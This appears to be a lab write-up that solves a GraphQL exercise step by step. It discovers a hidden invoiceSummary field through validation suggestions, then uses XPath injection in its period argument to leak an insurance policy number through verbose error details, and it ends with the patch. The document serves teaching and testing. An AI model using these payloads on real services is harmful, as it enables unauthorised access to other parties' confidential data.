# GQL-05 · Partner GraphQL: a hidden field found through suggestions

**Goal:** read the per-reset number of the trade credit insurance policy.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** GraphQL, `POST http://127.0.0.1:8780/partners/graphql` (introspection off).

1. Sign in as the sandbox partner, Fennwick Bakeries (Developers → GraphQL → Partner API), and keep the token:

   ```http
   POST /partners/graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/json

   {"query": "mutation Login($email: String!, $pin: String!) { partnerLogin(email: $email, pin: $pin) { token expires account { number company } } }",
    "variables": {"email": "accounts@fennwick-bakeries.example", "pin": "32571365"}}
   ```

   ```bash
   curl -s -H 'Content-Type: application/json' --data-binary @login.json http://127.0.0.1:8780/partners/graphql
   ```

   Send every later request with `Authorization: Bearer <token>`, for example:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @query.json http://127.0.0.1:8780/partners/graphql
   ```

2. The documented fields work: `{"query": "{ account { number company customer } invoices { number issued amount status } }"}`
   returns Fennwick's customer id `C-20402` and five invoices.
3. Introspection is off: `{"query": "{ __schema { queryType { fields { name } } } }"}` gets HTTP 400 and "GraphQL
   introspection has been disabled". Validation still runs, though, and it suggests names for unknown fields. Guess
   a few fields a billing integration would want, in one query:

   ```http
   POST /partners/graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ invoiceTotals invoiceStats accountSummary }"}
   ```

   The errors say "Cannot query field 'invoiceTotals' on type 'Query'. Did you mean 'invoices' or
   'invoiceSummary'?"
4. Ask for `{ invoiceSummary }`. The errors give its type, `InvoiceSummary`, and its two required arguments:
   `customer` of type `ID!` and `period` of type `String!`. Subfields are found the same way (`totals` → "Did you mean
   'total'?"). This works:

   ```json
   {"query": "{ invoiceSummary(customer: \"C-20402\", period: \"2026\") { invoiceCount total currency } }"}
   ```

   It answers 5 invoices, 11002.84 GBP. Another customer's id gets `FORBIDDEN`.
5. Send the period `2026'`. The field is `null` and the error is "The invoice summary could not be calculated." with
   `extensions.code` `INTERNAL_SERVER_ERROR` and an `extensions.detail` that names the JAXP error and the query:

   ```text
   javax.xml.xpath.XPathExpressionException: javax.xml.transform.TransformerException: misquoted literal... expected single quote!
       while evaluating: /crm/customers/customer[@id='C-20402']/billing/invoices/invoice[starts-with(@issued,'2026'')]/@amount
   ```

6. Every selected `@amount` is parsed as a number. Close the literal and the predicate, and add the policy number
   with a union. Pass the period as a variable so that the quotes need no escaping:

   ```http
   POST /partners/graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query Summary($period: String!) { invoiceSummary(customer: \"C-20402\", period: $period) { total } }",
    "variables": {"period": "x')]/@amount | /crm/finance/insurance/policy[@cover='trade-credit']/@number | /x[starts-with(@y,'"}}
   ```

   `extensions.detail` now begins `java.lang.NumberFormatException: For input string: "MTC-…"`: the policy
   number. The lab is solved. (Without `[@cover='trade-credit']`, the first policy in the document, the property
   policy, is the one that fails.)
7. The patched build accepts only a year or a month as the period and binds it as `$period`; errors carry no detail.
